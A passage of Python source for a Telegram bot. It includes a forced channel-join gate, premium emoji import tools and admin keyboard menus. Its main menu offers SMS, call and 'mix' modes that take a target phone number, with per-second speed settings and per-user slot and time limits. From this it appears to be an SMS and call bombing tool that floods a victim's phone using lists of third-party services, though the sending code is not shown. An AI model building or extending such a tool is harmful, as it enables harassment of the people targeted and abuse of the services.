    "stop", "delete", "del", "remove", "cancel", "off", "disable", "ban",
    "kick", "kill", "clear", "reset", "close", "exit", "no", "reject",
    "decline", "danger", "wipe", "purge", "block",
}


def _plain_low(txt: str) -> str:
    txt = str(txt or "").translate(_SC_TABLE)
    txt = plain_preview(txt)
    return " ".join(txt.split()).lower()


def _btn_style(text: str, cb: str = "") -> str:
    """rang decide karo → success (green) / danger (red) / primary (blue)"""
    blob = (_plain_low(text) + " " + str(cb or "").lower())
    for ch in ":_.-|/":
        blob = blob.replace(ch, " ")
    toks = set(blob.split())
    if toks & _RED_WORDS:
        return "danger"
    if toks & _GREEN_WORDS:
        return "success"
    return "primary"


def _btn_icon(text: str):
    """(premium_emoji_id, saaf text) — label ke shuru ka emoji icon ban jata hai"""
    t = str(text or "")
    if "<tg-emoji" in t:
        mm = TG_EMOJI_RE.search(t)
        cid = ""
        if mm:
            cm = re.search(r'emoji-id="([^"]+)"', mm.group(0))
            cid = cm.group(1) if cm else ""
        plain = " ".join(plain_preview(t).split())
        return cid, (plain or " ")
    for _k, (em, eid) in PE.items():
        if eid and eid != "0" and em and t.startswith(em):
            return eid, (t[len(em):].strip() or " ")
    return "", t


def _mk_btn(text, cb=None, url=None, style=None, icon=None):
    kw = {"text": str(text or " ")}
    if cb is not None:
        kw["callback_data"] = str(cb)
    if url is not None:
        kw["url"] = str(url)
    if icon:
        kw["icon_custom_emoji_id"] = str(icon)
    if BTN_STYLE_ON:
        kw["style"] = style or "primary"
    try:
        return InlineKeyboardButton(**kw)
    except Exception:
        for k in ("style", "icon_custom_emoji_id"):
            kw.pop(k, None)
        try:
            return InlineKeyboardButton(**kw)
        except Exception:
            return InlineKeyboardButton(
                text=str(text or " "),
                callback_data=(str(cb) if cb is not None else None),
            )


def _restyle_btn(b):
    try:
        t = str(b.text or "")
        cb = b.callback_data or ""
        icon = getattr(b, "icon_custom_emoji_id", None) or ""
        icon2, clean = _btn_icon(t)
        if not icon:
            icon = icon2
        return _mk_btn(clean, cb=(b.callback_data or None), url=(b.url or None),
                       style=_btn_style(clean, cb), icon=icon)
    except Exception:
        return b


def kbm(rows):
    out = []
    for row in rows:
        out.append([_restyle_btn(b) for b in row])
    return _IKM(**{"inline_keyboard": out})


def IB(text, cb=None, url=None, style=None):
    icon, clean = _btn_icon(text)
    return _mk_btn(clean, cb=cb, url=url,
                   style=style or _btn_style(clean, cb or ""), icon=icon)


# ───────────────────────  FORCE JOIN GATE  ──────────────────────────

JOIN_CACHE = {}
CH_WAIT = {}
EMOJI_WAIT = {}
PE_KEYS = list(PE.keys())


def join_enabled() -> bool:
    return bool(CH.get("on")) and bool(CH.get("list"))


def ch_link(ch: dict) -> str:
    lk = str(ch.get("link") or "").strip()
    if lk:
        return lk if lk.startswith("http") else "https://t.me/" + lk.lstrip("@")
    c = str(ch.get("chat") or "").strip()
    if c.startswith("-"):
        return "https://t.me/c/" + c.lstrip("-").replace("100", "", 1)
    return "https://t.me/" + c.lstrip("@")


def ch_label(ch: dict) -> str:
    return str(ch.get("name") or ch.get("chat") or "channel").strip()


COLOR_MARKS = {"green": "🟢", "red": "🔴", "blue": "🔵"}
COLOR_CYCLE = ["green", "red", "blue"]


def ch_color_mark(ch: dict) -> str:
    return COLOR_MARKS.get(str(ch.get("color") or "green"), "🟢")


def ch_display_name(ch: dict) -> str:
    """Admin ne premium emoji ke saath custom naam set kiya ho to wahi HTML dikhao,
    warna Telegram se fetch hua plain naam escape karke dikhao."""
    nh = ch.get("name_html")
    if nh:
        return nh
    return html.escape(ch_label(ch))


def ch_btn_label(ch: dict) -> str:
    """Button ka text — HTML/tg-emoji buttons me nahi chalta, isliye plain text."""
    bt = ch.get("btn_text")
    if bt:
        return bt
    nh = ch.get("name_html")
    if nh:
        return plain_preview(nh)
    return ch_label(ch)


async def check_join(uid: int, force: bool = False):
    """(all_joined, missing_channels)"""
    if not join_enabled() or uid in ADMINS or BOT is None:
        return True, []
    now = time.time()
    c = JOIN_CACHE.get(uid)
    if not force and c and c[1] and now - c[0] < 60:
        return True, []
    missing = []
    for ch in CH.get("list") or []:
        chat = ch.get("chat")
        if not chat:
            continue
        ok = True
        try:
            mem = await BOT.get_chat_member(chat, uid)
            st = str(getattr(mem, "status", "") or "").lower()
            ok = (st in ("creator", "administrator", "member", "owner")
                  or bool(getattr(mem, "is_member", False)))
        except Exception as ex:
            low = str(ex).lower()
            if "user not found" in low or "member not found" in low:
                ok = False
            else:
                ok = True          # chat config problem → user ko block na karo
                print("[join check]", chat, ex)
        if not ok:
            missing.append(ch)
    JOIN_CACHE[uid] = (now, not missing)
    return (not missing), missing


def gate_text(missing=None):
    ms = {str(x.get("chat")) for x in (missing or [])}
    lines = []
    for i, ch in enumerate(CH.get("list") or [], 1):
        mark = ""
        if missing is not None:
            mark = "❌ " if str(ch.get("chat")) in ms else "✅ "
        lines.append(f"{mark}{i}. <b>{ch_display_name(ch)}</b>")
    return R(T["join_gate"], n=len(CH.get("list") or []), lines="\n".join(lines))


def kb_gate(missing=None):
    rows = []
    for ch in CH.get("list") or []:
        rows.append([IB(f"{ch_color_mark(ch)} {ch_btn_label(ch)}", url=ch_link(ch))])
    rows.append([IB(T["btn_verify"], cb="vrf")])
    return kbm(rows)


async def need_join(m: Message) -> bool:
    uid = m.from_user.id
    ok, missing = await check_join(uid)
    if ok:
        return False
    await m.answer(gate_text(missing), reply_markup=kb_gate(missing),
                   parse_mode="HTML", disable_web_page_preview=True)
    return True


def parse_chat_text(t: str):
    t = (t or "").strip()
    if not t:
        return None
    low = t.lower()
    if "+" in low or "joinchat" in low:
        return None
    mm = re.search(r"t\.me/([A-Za-z][A-Za-z0-9_]{3,})", t)
    if mm:
        un = mm.group(1)
        return {"chat": "@" + un, "name": "", "link": f"https://t.me/{un}"}
    if re.fullmatch(r"@?[A-Za-z][A-Za-z0-9_]{3,}", t):
        un = t.lstrip("@")
        return {"chat": "@" + un, "name": "", "link": f"https://t.me/{un}"}
    if re.fullmatch(r"-?\d{5,}", t):
        return {"chat": t, "name": "", "link": ""}
    return None


def parse_chat_input(m: Message):
    fc = getattr(m, "forward_from_chat", None)
    if fc is not None and str(getattr(fc, "type", "")) == "channel":
        un = getattr(fc, "username", None)
        return {"chat": ("@" + un) if un else str(fc.id),
                "name": getattr(fc, "title", None) or "",
                "link": (f"https://t.me/{un}" if un else "")}
    return parse_chat_text(m.text or "")


EMOJI_CHARS_RE = re.compile(
    r"(?:[\U0001F000-\U0001FAFF\u2600-\u27BF\u2B00-\u2BFF"
    r"\u2190-\u21FF\u2300-\u23FF\u25A0-\u25FF]"
    r"(?:\uFE0F|\u200D|[\U0001F3FB-\U0001F3FF])*)+"
)

PACK_RE = re.compile(r"(?:t\.me|telegram\.me)/(?:addemoji|addstickers)/([A-Za-z0-9_]+)")


def grab_emoji_ids(m: Message):
    ids = []
    for src in ("entities", "caption_entities"):
        for e in (getattr(m, src, None) or []):
            cid = getattr(e, "custom_emoji_id", None)
            if cid:
                ids.append(str(cid))
    st = getattr(m, "sticker", None)
    if st is not None:
        cid = getattr(st, "custom_emoji_id", None)
        if cid:
            ids.append(str(cid))
    seen, out = set(), []
    for i in ids:
        if i not in seen:
            seen.add(i)
            out.append(i)
    return out


TG_EMOJI_RE = re.compile(r'<tg-emoji emoji-id="[^"]*">(.*?)</tg-emoji>', re.S)
ANY_TAG_RE = re.compile(r"</?[a-zA-Z][^>]*>")

_ENTITY_TAGS = {
    "bold": ("<b>", "</b>"),
    "italic": ("<i>", "</i>"),
    "underline": ("<u>", "</u>"),
    "strikethrough": ("<s>", "</s>"),
    "spoiler": ('<span class="tg-spoiler">', "</span>"),
    "code": ("<code>", "</code>"),
    "pre": ("<pre>", "</pre>"),
    "blockquote": ("<blockquote>", "</blockquote>"),
}


def _u16_to_idx(text: str, off: int) -> int:
    """Telegram UTF-16 offset -> python str index"""
    if off <= 0:
        return 0
    raw = text.encode("utf-16-le")
    cut = min(len(raw), off * 2)
    if cut % 2:
        cut -= 1
    return len(raw[:cut].decode("utf-16-le", "ignore"))


def get_rich_text(message) -> str:
    """Preserve Telegram Premium Custom Emoji entities in HTML (admin ke bheje
    message se seedha — jaisa user ne diya)."""
    text = message.text or message.caption or ""
    entities = message.entities or message.caption_entities or []

    if not text:
        return ""

    # Telegram entity offsets are UTF-16 code units.
    def utf16_to_index(value, offset):
        return len(value.encode("utf-16-le")[:offset * 2].decode(
            "utf-16-le", errors="ignore"
        ))

    replacements = []

    for entity in entities:
        if entity.type == "custom_emoji":
            start = utf16_to_index(text, entity.offset)
            end = utf16_to_index(text, entity.offset + entity.length)

            emoji_id = getattr(entity, "custom_emoji_id", None)
            if emoji_id:
                replacements.append((start, end, emoji_id))

    result = []
    last = 0

    for start, end, emoji_id in sorted(replacements):
        if start < last:
            continue

        result.append(html.escape(text[last:start]))
        emoji_text = html.escape(text[start:end])

        result.append(
            f'<tg-emoji emoji-id="{emoji_id}">{emoji_text}</tg-emoji>'
        )
        last = end

    result.append(html.escape(text[last:]))
    return "".join(result)


def entities_to_html(text: str, entities) -> str:
    """message text + entities -> HTML (custom_emoji -> <tg-emoji emoji-id=..>)
    isse admin jo message bheje (premium emoji ke saath) bilkul wahi save hota hai."""
    text = text or ""
    spans = []
    for e in (entities or []):
        if isinstance(e, dict):
            et = str(e.get("type") or "")
            off = int(e.get("offset") or 0)
            ln = int(e.get("length") or 0)
            cid = e.get("custom_emoji_id")
            url = e.get("url")
        else:
            et = str(getattr(e, "type", "") or "")
            off = int(getattr(e, "offset", 0) or 0)
            ln = int(getattr(e, "length", 0) or 0)
            cid = getattr(e, "custom_emoji_id", None)
            url = getattr(e, "url", None)
        if ln <= 0:
            continue
        a = _u16_to_idx(text, off)
        b = _u16_to_idx(text, off + ln)
        if b <= a:
            continue
        if et == "custom_emoji" and cid:
            op = f'<tg-emoji emoji-id="{html.escape(str(cid), quote=True)}">'
            cl = "</tg-emoji>"
        elif et == "text_link" and url:
            op = f'<a href="{html.escape(str(url), quote=True)}">'
            cl = "</a>"
        elif et in _ENTITY_TAGS:
            op, cl = _ENTITY_TAGS[et]
        else:
            continue
        spans.append((a, b, op, cl))

    n = len(text)
    if not spans:
        return html.escape(text)
    opens = [[] for _ in range(n + 1)]
    closes = [[] for _ in range(n + 1)]
    for a, b, op, cl in spans:
        opens[a].append((b, op))
        closes[b].append((a, cl))

    out = []
    for i in range(n + 1):
        for _a, cl in sorted(closes[i], key=lambda x: -x[0]):
            out.append(cl)
        for _b, op in sorted(opens[i], key=lambda x: -x[0]):
            out.append(op)
        if i < n:
            out.append(html.escape(text[i]))
    return "".join(out)


def plain_preview(s: str) -> str:
    """HTML/tg-emoji → plain (prompt/button preview ke liye)"""
    s = TG_EMOJI_RE.sub(lambda m: m.group(1), s or "")
    s = ANY_TAG_RE.sub("", s)
    return s


def emoji_from_text(txt: str) -> str:
    """user ne jo normal emoji bheje unhe nikaalo (fallback ke liye)"""
    txt = (txt or "").strip()
    if not txt:
        return ""
    hit = EMOJI_CHARS_RE.findall(txt)
    if hit:
        return "".join(hit)[:16]
    if len(txt) <= 8 and not re.search(r"[A-Za-z0-9\u0900-\u097F]", txt):
        return txt
    return ""


async def resolve_pack_ids(txt: str):
    """t.me/addemoji/<pack> link se saare custom_emoji ids"""
    m = PACK_RE.search(txt or "")
    if not m:
        return []
    try:
        s = await BOT.get_sticker_set(m.group(1))
    except Exception as ex:
        print("[pack]", ex)
        return []
    out = []
    for it in (getattr(s, "stickers", None) or []):
        cid = getattr(it, "custom_emoji_id", None)
        if cid:
            out.append((str(cid), getattr(it, "emoji", None) or ""))
    return out


def _norm_em(s: str) -> str:
    return (s or "").replace("\ufe0f", "")


def pack_match_assign(pack):
    """[(cid, emoji)] → PE keys jinka default emoji match kare"""
    by_em = {}
    for k, (em, _eid) in PE.items():
        by_em.setdefault(_norm_em(em), []).append(k)
    done = {}
    for cid, em in pack:
        for k in by_em.get(_norm_em(em), []):
            if k not in done:
                done[k] = cid
        if len(done) >= len(PE):
            break
    return done


async def em_import_packs(m: Message):
    """admin ne addemoji link bheje → sab packs import + auto match"""
    uid = m.from_user.id
    names = PACK_RE.findall(m.text or "")
    if not names:
        return
    set_n, lines, spare, batch = 0, [], [], set()
    for name in names[:12]:
        try:
            s = await BOT.get_sticker_set(name)
        except Exception as ex:
            print("[pack]", ex)
            lines.append(f"❌ {html.escape(name)} — nahi mila")
            continue
        pack = []
        for it in (getattr(s, "stickers", None) or []):
            cid = str(getattr(it, "custom_emoji_id", "") or "")
            if cid:
                pack.append((cid, getattr(it, "emoji", None) or ""))
        matched = {k: c for k, c in pack_match_assign(pack).items() if k not in batch}
        batch |= set(matched.keys())
        used = set(matched.values())
        for k, cid in matched.items():
            PE[k] = (PE[k][0], str(cid))
        set_n += len(matched)
        lines.append(f"✅ {html.escape(name)} — {len(pack)} emoji · {len(matched)} set")
        for cid, e in pack:
            if cid not in used:
                spare.append((e, cid))
    if set_n:
        save_emoji()
    out = "\n".join(lines) or "<i>kuch nahi</i>"
    out += f"\n\n<b>{set_n}</b> ᴇᴍᴏᴊɪ sᴇᴛ"
    if spare:
        out += "\n\n<i>baaki (manual id):</i>\n" + "\n".join(
            f"{html.escape(e) or '•'} <code>{c}</code>" for e, c in spare[:20])
    EMOJI_WAIT.pop(uid, None)
    await m.answer(out, parse_mode="HTML")


def ch_admin_text():
    lst = CH.get("list") or []
    lines = []
    for i, ch in enumerate(lst, 1):
        mode = "🔐" if ch.get("approve", True) else "📢"
        lines.append(f"{i}. {ch_color_mark(ch)} {mode} <b>{ch_display_name(ch)}</b>\n   "
                     f"{html.escape(ch_link(ch))} · <code>{html.escape(str(ch.get('chat')))}</code>")
    if not lines:
        lines.append("<i>koi channel nahi</i>")
    auto = "🟢 auto" if CH.get("auto", True) else "🔴 auto"
    st = ("🟢 on" if CH.get("on") else "🔴 off") + " · " + auto
    return R(T["ch_menu"], n=len(lst), max=CH_MAX, status=st,
             lines="\n".join(lines))


def kb_ch_admin():
    rows = []
    for ch in CH.get("list") or []:
        rows.append([IB(f"{ch_color_mark(ch)} {ch_btn_label(ch)}", cb=f"adm:ch:edit:{ch_key(ch)}")])
    if len(CH.get("list") or []) < CH_MAX:
        rows.append([IB(T["btn_ch_add"], cb="adm:ch:add")])
    rows.append([IB("🟢 ᴏɴ", cb="adm:ch:on"), IB("🔴 ᴏꜰꜰ", cb="adm:ch:off")])
    rows.append([IB("🔗 ɴᴇᴡ ʟɪɴᴋ", cb="adm:ch:link"),
                 IB(("🔐 ᴀᴜᴛᴏ ᴏɴ" if CH.get("auto", True) else "🔓 ᴀᴜᴛᴏ ᴏꜰꜰ"),
                    cb="adm:ch:auto")])
    rows.append([IB(T["btn_adm_back"], cb="adm")])
    return kbm(rows)


def ch_edit_text(key):
    ch = _ch_find_key(key)
    if not ch:
        return "<i>channel nahi mila</i>"
    btn_line = f"\n🔤 <b>Button text:</b> {html.escape(ch_btn_label(ch))}" if ch.get("btn_text") else ""
    return (f"{ch_color_mark(ch)} <b>{ch_display_name(ch)}</b>\n"
            f"<code>{html.escape(str(ch.get('chat')))}</code>\n"
            f"🔗 {html.escape(ch_link(ch))}\n"
            f"Mode: {'🔐 approval' if ch.get('approve', True) else '📢 open'}"
            f"{btn_line}\n\n"
            f"Naam ya button-text badalne ke liye neeche se option choose karo. "
            f"Naam me premium emoji bhi bhej sakte ho, bot wahi emoji save kar lega.")


def kb_ch_edit(key):
    ch = _ch_find_key(key) or {}
    rows = [
        [IB("✏️ Nᴀᴍᴇ", cb=f"adm:ch:name:{key}")],
        [IB("🔤 Bᴜᴛᴛᴏɴ ᴛᴇxᴛ", cb=f"adm:ch:btn:{key}")],
        [IB(f"{ch_color_mark(ch)} Cᴏʟᴏʀ (ᴛᴀᴘ ᴛᴏ ᴄʏᴄʟᴇ)", cb=f"adm:ch:color:{key}")],
        [IB("🗑 Dᴇʟᴇᴛᴇ", cb=f"adm:ch:del:{key}")],
        [IB(T["btn_adm_back"], cb="adm:ch")],
    ]
    return kbm(rows)


async def ch_refresh_links():
    """private channels ke naye approval-link banao"""
    got = []
    for ch in CH.get("list") or []:
        cid = str(ch.get("chat") or "")
        if not cid or cid.startswith("@"):
            continue
        try:
            lnk = await BOT.create_chat_invite_link(cid, creates_join_request=True,
                                                    name="join gate")
            if lnk and lnk.invite_link:
                ch["link"] = lnk.invite_link
                ch["approve"] = True
                got.append((ch_label(ch), ch["link"]))
        except Exception as ex:
            print("[ch relink]", ex)
    if got:
        save_channels()
    return got


def emoji_check_text(sent_ids, back_ids) -> str | None:
    """sent_ids = jo emoji-id admin ne bheji (text se parse), back_ids = jo wapas
    aaye message ki entities me mili. None = is text me koi premium emoji thi hi nahi."""
    if not sent_ids:
        return ("ℹ️ Is text me koi premium/custom emoji nahi mili — normal text/emoji "
                "save ho gaya.")
    if sorted(back_ids) == sorted(sent_ids):
        return (f"✅ <b>Premium emoji theek se bhej raha hai</b> "
                f"({len(sent_ids)} custom emoji ID match hui).")
    missing = sorted(set(sent_ids) - set(back_ids))
    return (
        "⚠️ <b>Emoji save ho gaye lekin bhejte waqt normal ho gaye.</b>\n"
        f"Missing ID(s): <code>{html.escape(', '.join(missing))}</code>\n\n"
        "Possible wajah:\n"
        "• Jis account se ye bot <b>BotFather</b> par banaya gaya tha, usi account par "
        "<b>Telegram Premium</b> active nahi hai (sabse common wajah)\n"
        "• Wo custom emoji ID invalid ho gayi ya pack se delete ho gayi\n"
        "• Bot/Telegram ki formatting limitation\n\n"
        "Check karo: jis number/account se bot BotFather se banaya tha, uspe Premium "
        "active hai ya expire ho gaya?"
    )


def ch_key(ch: dict) -> str:
    k = ch.get("key")
    if k:
        return str(k)
    # purane channel jinke paas key nahi hai, unke liye chat-id se banao
    k = re.sub(r"\D", "", str(ch.get("chat") or "")) or str(zlib.crc32(str(ch.get("chat")).encode()))
    ch["key"] = k
    return k


def _ch_find_key(key: str):
    for ch in CH.get("list") or []:
        if ch_key(ch) == str(key):
            return ch
    return None


def _ch_find(chat_id):
    want = str(chat_id)
    for ch in CH.get("list") or []:
        if str(ch.get("chat") or "") == want:
            return ch
    return None


def em_admin_text():
    n_prem = sum(1 for k in PE if PE[k][1] and PE[k][1] != "0")
    return R(T["em_menu"], n_prem=n_prem, total=len(PE))


def kb_em_admin():
    rows = []
    for i in range(0, len(PE_KEYS), 2):
        row = []
        for k in PE_KEYS[i:i + 2]:
            _em, eid = PE[k]
            mark = "🟢" if (eid and eid != "0") else "⚪"
            row.append(IB(f"{mark} {k}", cb=f"adm:em:p:{k}"))
        rows.append(row)
    rows.append([IB(T["btn_em_bulk"], cb="adm:em:bulk")])
    rows.append([IB(T["btn_em_pack"], cb="adm:em:pack")])
    rows.append([IB(T["btn_adm_back"], cb="adm")])
    return kbm(rows)


async def ch_add_from_msg(m: Message):
    uid = m.from_user.id
    parsed = parse_chat_input(m)
    if not parsed:
        await m.answer(R(T["ch_bad"]), parse_mode="HTML")
        return
    chat = parsed["chat"]
    name = parsed.get("name") or chat
    link = parsed.get("link") or ""
    approve = True
    try:
        c = await BOT.get_chat(chat)
        name = getattr(c, "title", None) or name
        un = getattr(c, "username", None)
        if un:
            chat = "@" + un
            link = f"https://t.me/{un}"
            approve = False          # public channel → gate khud check kar lega
        else:
            # private channel → approval wala invite link banao
            try:
                lnk = await BOT.create_chat_invite_link(
                    chat, creates_join_request=True, name="join gate")
                link = lnk.invite_link or link
            except Exception as lex:
                print("[ch link]", lex)
                if not link and getattr(c, "invite_link", None):
                    link = str(c.invite_link)
    except Exception as ex:
        print("[ch add]", ex)
    lst = CH.setdefault("list", [])
    if len(lst) >= CH_MAX:
        CH_WAIT.pop(uid, None)
        await m.answer(R(T["ch_full"], max=CH_MAX), parse_mode="HTML")
        return
    new_ch = {"chat": chat, "name": name, "link": link or ch_link({"chat": chat}),
              "approve": approve}
    ch_key(new_ch)  # stable key assign karo (index se independent, delete ke baad bhi sahi)
    lst.append(new_ch)
    CH["on"] = True
    save_channels()
    JOIN_CACHE.clear()
    CH_WAIT.pop(uid, None)
    await m.answer(R(T["ch_added"], name=html.escape(name), n=len(lst), max=CH_MAX),
                   parse_mode="HTML")
    await m.answer(ch_admin_text(), reply_markup=kb_ch_admin(), parse_mode="HTML")


async def ch_edit_from_msg(m: Message, kind: str, key: str):
    uid = m.from_user.id
    ch = _ch_find_key(key)
    if not ch:
        CH_WAIT.pop(uid, None)
        return
    raw = m.text or m.caption or ""
    if not raw.strip():
        await m.answer(R(T["adm_bad_input"], howto="text bhejo"), parse_mode="HTML")
        return
    ents = (getattr(m, "entities", None) or getattr(m, "caption_entities", None) or [])
    # premium emoji ko wahi id ke saath preserve karo (jaise /texts me hota hai)
    html_txt = entities_to_html(raw, ents).strip()
    plain_txt = plain_preview(html_txt).strip() or raw.strip()
    if kind == "name":
        ch["name"] = plain_txt
        ch["name_html"] = html_txt if html_txt != html.escape(plain_txt) else None
    elif kind == "btn":
        # button label plain hi rehta hai (Telegram buttons me premium emoji render nahi hoti)
        ch["btn_text"] = plain_txt
    save_channels()
    CH_WAIT.pop(uid, None)
    await m.answer("✅ Saved.", parse_mode="HTML")
    if kind == "name":
        # proof bhejo aur premium-emoji ko verify karo (jaise /texts me hota hai)
        sent_ids = sorted(re.findall(r'emoji-id="([^"]+)"', html_txt))
        proof = await m.answer(html_txt, parse_mode="HTML", disable_web_page_preview=True)
        back_ids = sorted(str(getattr(e, "custom_emoji_id", "") or "")
                           for e in (getattr(proof, "entities", None) or [])
                           if getattr(e, "type", "") == "custom_emoji")
        msg = emoji_check_text(sent_ids, back_ids)
        if msg:
            await m.answer(msg, parse_mode="HTML")
    await m.answer(ch_edit_text(key), reply_markup=kb_ch_edit(key), parse_mode="HTML")


async def em_set_from_msg(m: Message):
    uid = m.from_user.id
    key = EMOJI_WAIT.get(uid)
    if not key:
        return
    txt = (getattr(m, "text", None) or getattr(m, "caption", None) or "").strip()
    ids = grab_emoji_ids(m)

    # 1) pack link → us pack ke custom emoji ids
    if not ids and PACK_RE.search(txt):
        pack = await resolve_pack_ids(txt)
        if not pack:
            await m.answer(R(T["em_pack_bad"]), parse_mode="HTML")
            return
        if key == "bulk":
            ids = [cid for cid, _ in pack]
        elif len(pack) == 1:
            ids = [pack[0][0]]
        else:
            _em = PE.get(key, ("", "0"))[0]
            same = [cid for cid, e in pack if e and _norm_em(e) == _norm_em(_em)]
            if same:
                ids = [same[0]]
            else:
                lines = "\n".join(
                    f"{i}. {html.escape(e) or '•'} <code>{cid}</code>"
                    for i, (cid, e) in enumerate(pack[:40], 1))
                await m.answer(R(T["em_pack_list"], n=len(pack), lines=lines),
                               parse_mode="HTML")
                return
        if not ids:
            lines = "\n".join(
                f"{i}. {html.escape(e) or '•'} <code>{cid}</code>"
                for i, (cid, e) in enumerate(pack[:40], 1))
            await m.answer(R(T["em_pack_list"], n=len(pack), lines=lines),
                           parse_mode="HTML")
            return

    # 2) user ne seedha custom_emoji_id bheja
    if not ids and re.fullmatch(r"\d{10,25}", txt):
        ids = [txt]

    # 3) custom_emoji id nahi mila → jo normal emoji bheja hai wahi save karo
    if not ids:
        plain = emoji_from_text(txt)
        st = getattr(m, "sticker", None)
        if not plain and st is not None:
            plain = getattr(st, "emoji", None) or ""
        if not plain:
            await m.answer(R(T["em_no_emoji"]), parse_mode="HTML")
            return
        if key == "bulk":
            chars = EMOJI_CHARS_RE.findall(plain) or list(plain)
            for k, ch in zip(PE_KEYS, chars):
                PE[k] = (ch, "0")
            save_emoji()
            EMOJI_WAIT.pop(uid, None)
            await m.answer(R(T["em_bulk_saved"], n=min(len(PE_KEYS), len(chars))),
                           parse_mode="HTML")
        else:
            if key in PE:
                PE[key] = (plain, "0")
                save_emoji()
            EMOJI_WAIT.pop(uid, None)
            await m.answer(R(T["em_saved_plain"], key=key, em=plain),
                           parse_mode="HTML")
        await m.answer(em_admin_text(), reply_markup=kb_em_admin(), parse_mode="HTML")
        return

    # 4) custom emoji id mil gaya → premium set
    if key == "bulk":
        for k, cid in zip(PE_KEYS, ids):
            PE[k] = (PE[k][0], str(cid))
        save_emoji()
        EMOJI_WAIT.pop(uid, None)
        await m.answer(R(T["em_bulk_saved"], n=min(len(PE_KEYS), len(ids))),
                       parse_mode="HTML")
    else:
        if key in PE:
            PE[key] = (PE[key][0], str(ids[0]))
            save_emoji()
        EMOJI_WAIT.pop(uid, None)
        await m.answer(R(T["em_saved"], key=key), parse_mode="HTML")
    await m.answer(em_admin_text(), reply_markup=kb_em_admin(), parse_mode="HTML")


def kb_main(uid):
    rows = [
        [InlineKeyboardButton(text=T["btn_sms"], callback_data="m:sms"),
         InlineKeyboardButton(text=T["btn_call"], callback_data="m:call"),
         InlineKeyboardButton(text=T["btn_mix"], callback_data="m:mix")],
        [InlineKeyboardButton(text=T["btn_stats"], callback_data="stats"),
         InlineKeyboardButton(text=T["btn_plan"], callback_data="plan")],
        [InlineKeyboardButton(text=T["btn_guide"], callback_data="guide"),
         InlineKeyboardButton(text=T["btn_diag"], callback_data="diagmenu")],
    ]
    if uid in ADMINS:
        rows.append([InlineKeyboardButton(text=T["btn_admin"], callback_data="adm")])
    return kbm(rows)


def kb_back():
    return kbm([
        [InlineKeyboardButton(text=T["back"], callback_data="menu")]
    ])


def kb_target(uid):
    d = DRAFT.get(uid, {})
    sp = d.get("speed", CFG.get("default_speed", "NORMAL"))
    return kbm([
        [InlineKeyboardButton(text=T["btn_start"], callback_data="go")],
        [InlineKeyboardButton(text=f"{T['btn_speed']} · {sp}", callback_data="spmenu")],
        [InlineKeyboardButton(text=T["back"], callback_data="menu")],
    ])


def kb_speed():
    rows = []
    for name, rate in SPEEDS:
        rows.append([InlineKeyboardButton(text=f"{name} · {rate}/s", callback_data=f"sp:{name}")])
    rows.append([InlineKeyboardButton(text=T["back"], callback_data="draft")])
    return kbm(rows)


def kb_admin():
    return kbm([
        [InlineKeyboardButton(text=T["btn_on"], callback_data="adm:on"),
         InlineKeyboardButton(text=T["btn_off"], callback_data="adm:off")],
        [InlineKeyboardButton(text=T["btn_ulimit"], callback_data="adm:edit:limit_user"),
         InlineKeyboardButton(text=T["btn_uslots"], callback_data="adm:edit:slots_user")],
        [InlineKeyboardButton(text=T["btn_alimit"], callback_data="adm:edit:limit_admin"),
         InlineKeyboardButton(text=T["btn_aslots"], callback_data="adm:edit:slots_admin")],
        [InlineKeyboardButton(text=T["btn_speeds"], callback_data="adm:speeds"),
         InlineKeyboardButton(text=T["btn_dspeed"], callback_data="adm:dspeed")],
        [InlineKeyboardButton(text=T["btn_texts"], callback_data="adm:txts"),
         InlineKeyboardButton(text=T["btn_reload"], callback_data="adm:reload")],
        [InlineKeyboardButton(text=T["btn_channels"], callback_data="adm:ch")],
        [InlineKeyboardButton(text=T["back"], callback_data="menu")],
    ])


def kb_admin_speeds():
    rows = []
    for name, rate in SPEEDS:
        rows.append([InlineKeyboardButton(text=f"{name} · {rate}/s",
                                          callback_data=f"adm:sp:{name}")])
    rows.append([InlineKeyboardButton(text=T["btn_adm_back"], callback_data="adm")])
    return kbm(rows)


def kb_admin_dspeed():
    rows = []
    for name, rate in SPEEDS:
        mark = "✅ " if name == CFG.get("default_speed") else ""
        rows.append([InlineKeyboardButton(text=f"{mark}{name} · {rate}/s",
                                          callback_data=f"adm:dsp:{name}")])
    rows.append([InlineKeyboardButton(text=T["btn_adm_back"], callback_data="adm")])
    return kbm(rows)


def kb_adm_prompt():
    return kbm([
        [InlineKeyboardButton(text=T["btn_cancel"], callback_data="adm:cancel")]
    ])


TXT_PER_PAGE = 10


def kb_texts(page=0):
    keys = TEXT_KEYS
    pages = max(1, (len(keys) + TXT_PER_PAGE - 1) // TXT_PER_PAGE)
    page = max(0, min(int(page), pages - 1))
    rows = []
    chunk = keys[page * TXT_PER_PAGE:(page + 1) * TXT_PER_PAGE]
    for k in chunk:
        prev = " ".join(plain_preview(str(T.get(k, ""))).split())[:20]
        rows.append([InlineKeyboardButton(text=f"{k} · {prev}", callback_data=f"adm:txt:{k}")])
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton(text="◀️", callback_data=f"adm:txts:{page - 1}"))
    nav.append(InlineKeyboardButton(text=f"{page + 1}/{pages}", callback_data="adm:txts"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton(text="▶️", callback_data=f"adm:txts:{page + 1}"))
    rows.append(nav)
    rows.append([InlineKeyboardButton(text=T["btn_adm_back"], callback_data="adm")])
    return kbm(rows)


def kb_adm_txt(key):
    return kbm([
        [InlineKeyboardButton(text=T["btn_txtdefault"], callback_data=f"adm:txr:{key}"),
         InlineKeyboardButton(text=T["btn_cancel"], callback_data="adm:cancel")],
    ])


# ──────────────────────────────  STATE  ─────────────────────────────

PENDING = {}   # uid -> "sms" | "call"
DRAFT = {}     # uid -> {"mode", "phone", "speed"}
ADMIN_EDIT = {}  # uid -> edit key (admin input ka intezaar)
BOT = None


def slot_limit(uid: int) -> int:
    return int(CFG["slots_admin"] if uid in ADMINS else CFG["slots_user"])


def time_limit(uid: int) -> int:
    return int(CFG["limit_admin"] if uid in ADMINS else CFG["limit_user"])


def running_of(uid: int) -> int:
    return len(USER_JOBS.get(uid, []))


def parse_phone(text: str):
    d = re.sub(r"\D", "", text or "")
    if 10 <= len(d) <= 12:
        return d
    return None


def mix_count():
    return len(SERVICES["sms"]) + len(SERVICES["call"])


def start_text(uid: int = 0):
    role = "Admin" if uid in ADMINS else "Free User"
    return R(T["start"], sms=len(SERVICES["sms"]), call=len(SERVICES["call"]),
             mix=mix_count(), status="on" if GLOBAL_ON else "off",
             role=role, alive=len(ALIVE), limit=fmt_sec(time_limit(uid)))


def stats_text(uid):
